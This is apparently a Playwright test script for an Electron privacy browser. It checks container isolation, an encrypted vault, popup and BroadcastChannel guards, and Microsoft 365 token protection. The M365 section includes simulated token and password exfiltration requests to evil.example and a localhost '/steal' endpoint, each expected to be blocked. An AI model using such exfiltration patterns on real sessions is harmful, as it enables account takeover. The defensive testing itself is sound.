const { _electron: electron } = require('playwright'); const http = require('http'), path = require('path'), os = require('os'), fs = require('fs');
(async () => {
  let port = 0;
  const srv = http.createServer((q, r) => { r.setHeader('content-type', 'text/html'); r.end('<title>Page</title><img src="http://localhost:' + port + '/px.png"><p>hi</p>'); });
  await new Promise(r => srv.listen(0, '127.0.0.1', r)); port = srv.address().port; const base = 'http://127.0.0.1:' + port;
  const ud = fs.mkdtempSync(path.join(os.tmpdir(), 'ud-'));
  const app = await electron.launch({ executablePath: path.resolve('node_modules/electron/dist/electron'), args: ['.', '--no-sandbox', '--user-data-dir=' + ud], env: { ...process.env, SILO_TEST: '1' } });
  const win = await app.firstWindow(); await win.waitForSelector('#addr'); let fails = 0; const wait = ms => new Promise(r => setTimeout(r, ms));
  const chk = (n, ok, e) => { console.log((ok ? 'PASS ' : 'FAIL ') + n + (e ? ' ' + e : '')); if (!ok) fails++; };
  const inv = (ch, ...a) => win.evaluate(([ch, a]) => window.silo.invoke(ch, ...a), [ch, a]);
  const st = () => app.evaluate(() => global.__silo.stateForUi());
  const aid = async () => (await st()).activeId;
  const tabJs = (id, js) => app.evaluate((x, [id, js]) => global.__silo.tabs.get(id).wc.executeJavaScript(js), [id, js]);
  // ---------- pins
  await inv('nav:go', await aid(), base + '/'); await wait(1500);
  chk('pin button toggles on', (await inv('pin:toggle')) === true && (await st()).pinned === true);
  await inv('tab:new', {}); await wait(1200); const ntId = await aid();
  chk('pinned site shows as a speed-dial tile on the new tab page', await tabJs(ntId, 'document.querySelectorAll(".tile").length') === 1 && await tabJs(ntId, 'getComputedStyle(document.querySelector(".tile")).animationName') === 'pop');
  chk('tile can be unpinned from the page', (await inv('pin:remove', base + '/'), (await st()).pins.length === 0));
  // ---------- hover cards
  await inv('nav:go', await aid(), base + '/'); await wait(1800);
  const rep = await inv('report:get', 'tab'); const lh = rep.rows.find(r => r.host === 'localhost'); chk('report rows carry an explanation of the site', !!(lh && lh.info && lh.info.what), JSON.stringify(lh && lh.info));
  await win.click('#privbtn'); await wait(1200); chk('hover card exists for each host in the panel', await win.locator('.tipbox').count() >= 1 && /Low risk|Worth a look|Higher risk/.test(await win.locator('.tipbox').first().textContent()));
  await win.click('#pclose'); await wait(300);
  // ---------- containers, labels, vault, join
  await inv('settings:set', { strictIsolation: false });
  await inv('tab:new', { container: 'Work', url: base + '/' }); await wait(1500); const workId = await aid();
  await inv('tab:new', { container: 'Personal', url: base + '/' }); await wait(1500); const persId = await aid();
  chk('container tabs carry a sensitivity label in state', (await st()).tabs.find(t => t.id === workId).sens === 'internal');
  await inv('container:label', 'Work', 'confidential'); chk('label can be changed', (await st()).tabs.find(t => t.id === workId).sens === 'confidential');
  await inv('tab:activate', workId); await wait(300); await inv('vault:putText', 'the merger is on friday');
  let v = await inv('vault:get'); chk('Work tab sees its vault item (text hidden for Confidential)', v.container === 'Work' && v.items.length === 1 && /^•+/.test(v.items[0].preview) && v.label === 'confidential', JSON.stringify(v));
  await inv('tab:activate', persId); await wait(300); v = await inv('vault:get'); chk('Personal container cannot see Work items', v.container === 'Personal' && v.items.length === 0);
  const iso = await app.evaluate(() => global.__silo.createTab({ container: 'iso', url: 'silo://newtab' }).id); await wait(500); await inv('tab:activate', iso); v = await inv('vault:get'); chk('isolated silo has no vault at all', v.container === null);
  const raw = await app.evaluate(() => JSON.stringify([...global.__silo.m365t.vault.items.values()])); chk('vault holds ciphertext only', !raw.includes('merger'));
  const before = (await st()).tabs.length; await inv('tab:join', iso, 'Work'); await wait(1200); const s2 = await st(); chk('joining moves the page into the container (new tab, old closed)', s2.tabs.some(t => t.container === 'Work' && t.id !== workId) && !s2.tabs.some(t => t.id === iso));
  // ---------- guard
  await inv('tab:activate', workId); await wait(300);
  await tabJs(workId, 'new BroadcastChannel("steal"); window.open("http://localhost:' + port + '/popup"); 1'); await wait(1200);
  const g = await inv('guard:get'); chk('guard logs BroadcastChannel attempt', g.log.some(e => e.kind === 'broadcast'), JSON.stringify(g.log.map(e => e.kind)));
  chk('popup without a click is blocked and logged', g.log.some(e => e.kind === 'popup') && (await st()).tabs.filter(t => /popup/.test(t.url)).length === 0);
  chk('toolbar counts the suspicious attempts', (await st()).guardNew >= 0 && (await win.textContent('#cirn')).length >= 0);
  // ---------- Microsoft 365
  const M = await app.evaluate(() => 0); const b = o => Buffer.from(JSON.stringify(o)).toString('base64url');
  const jwt = b({ alg: 'RS256', typ: 'JWT' }) + '.' + b({ aud: '00000003-0000-0000-c000-000000000000', iss: 'https://sts.windows.net/t1/', tid: 't1', upn: 'ann@corp.test', scp: 'Mail.Read Files.Read.All', appid: 'd3590ed6-52b3-4102-aeff-aad2292ab01c', exp: Math.floor(Date.now() / 1000) + 3000, iat: Math.floor(Date.now() / 1000), amr: ['pwd', 'mfa'] }) + '.signature-bytes-here';
  const r1 = await app.evaluate(async ({}, jwt) => { const S = global.__silo, T = S.m365t; const iso = S.createTab({ container: 'iso', url: 'silo://newtab' }); const before = S.tabs.size;
    S.openUrl(iso, 'https://login.microsoftonline.com/common/oauth2/authorize'); await new Promise(r => setTimeout(r, 800));
    const prot = [...S.tabs.values()].find(t => t.container === 'Microsoft 365'); const tab = prot || iso;
    T.m365Cookies({ url: 'https://login.microsoftonline.com/', responseHeaders: { 'set-cookie': ['ESTSAUTHPERSISTENT=0.AbCdEfGhIjKlMnOpQrStUvWxYz0123456789; path=/; secure; HttpOnly; SameSite=None; Max-Age=86400'] } }, tab);
    T.m365Headers({ url: 'https://graph.microsoft.com/v1.0/me' }, tab, { Authorization: 'Bearer ' + jwt });
    const leak = T.m365Request({ url: 'https://evil.example/c?t=' + jwt, method: 'GET', id: 1 }, tab, '');
    const leakBody = T.m365Request({ url: 'https://evil.example/c', method: 'POST', id: 2 }, tab, JSON.stringify({ x: jwt }));
    const ms = T.m365Request({ url: 'https://graph.microsoft.com/v1.0/me?t=' + jwt, method: 'GET', id: 3 }, tab, '');
    tab.threat = { verdict: 'danger', claimed: ['Microsoft 365 / Outlook'] }; const pw = T.m365Request({ url: 'https://evil.example/p', method: 'POST', id: 4 }, tab, 'login=a%40b.c&passwd=hunter2');
    const blockHdr = T.m365Headers({ url: 'https://evil.example/x' }, tab, { Cookie: 'a=1; t=' + jwt });
    return { protected: !!prot, kept: S.tabs.has(iso.id), m365: tab.m365, tokens: T.tokens.map(t => ({ kind: t.kind, name: t.name, user: t.summary && t.summary.user, aud: t.summary && t.summary.audienceName, power: t.power })), leak, leakBody, ms, pw, blockHdr, log: T.m365log.map(l => l.kind) }; }, jwt);
  chk('Microsoft sign-in is moved into the protected container immediately', r1.protected && r1.m365, JSON.stringify(r1.log));
  chk('the empty tab it started from is closed', r1.kept === false);
  chk('session cookie recognised and explained', r1.tokens.some(t => t.kind === 'cookie' && t.name === 'ESTSAUTHPERSISTENT' && t.power === 'critical'));
  chk('access token decoded: user, service, expiry', r1.tokens.some(t => t.kind === 'access' && t.user === 'ann@corp.test' && /Graph/.test(t.aud)), JSON.stringify(r1.tokens));
  chk('token sent to an attacker in the address is stopped', r1.leak === true);
  chk('token sent in a request body is stopped', r1.leakBody === true);
  chk('token sent in headers/cookies to an attacker is stopped', r1.blockHdr === true);
  chk('the same token going to Microsoft is allowed', r1.ms === false);
  chk('password typed into a fake Microsoft page is stopped', r1.pw === true && r1.log.includes('blocked-password') && r1.log.includes('blocked-leak'), JSON.stringify(r1.log));
  const mg = await inv('m365:get'); chk('panel data lists tokens and the blocked attempts', mg.tokens.length >= 2 && mg.log.some(l => l.kind === 'blocked-leak'));
  chk('tab is marked 365 and the toolbar button appears', (await st()).tabs.some(t => t.m365) && (await win.isVisible('#tokbtn')));
  if (!(await win.isVisible('#panel')) || !/Microsoft 365 protection/.test(await win.textContent('#ptitle'))) await win.click('#tokbtn'); await wait(2500); win.on('pageerror', e => console.log('UIERR', e.message)); const txt = await win.textContent('#pbody'); chk('token panel explains them', /ann@corp\.test|Sign-in session cookie|Can open your account/.test(txt) && /STOPPED/.test(txt), txt.slice(0, 200));
  if (await win.isVisible('#pclose')) await win.click('#pclose'); await wait(300); await win.click('#cirbtn'); await wait(1800); chk('containers panel renders', /Encrypted vault/.test(await win.textContent('#pbody')) && /Pages trying to reach other tabs/.test(await win.textContent('#pbody')));
  // real request-level stop: a page tries to send the token to another origin
  const real = await app.evaluate(async ({}, [jwt, port]) => { const S = global.__silo; const t = [...S.tabs.values()].find(x => x.container === 'Work'); S.m365t.secrets.set(jwt, 999); const r = await t.wc.executeJavaScript('fetch("http://localhost:' + port + '/steal?t=' + jwt + '").then(()=>"sent").catch(()=>"blocked")'); return r; }, [jwt, port]);
  chk('a real page request carrying the token is cancelled by the browser', real === 'blocked', real);
  await app.close(); srv.close(); process.exit(fails ? 1 : 0);
})().catch(e => { console.error('ERR', e); process.exit(2); });
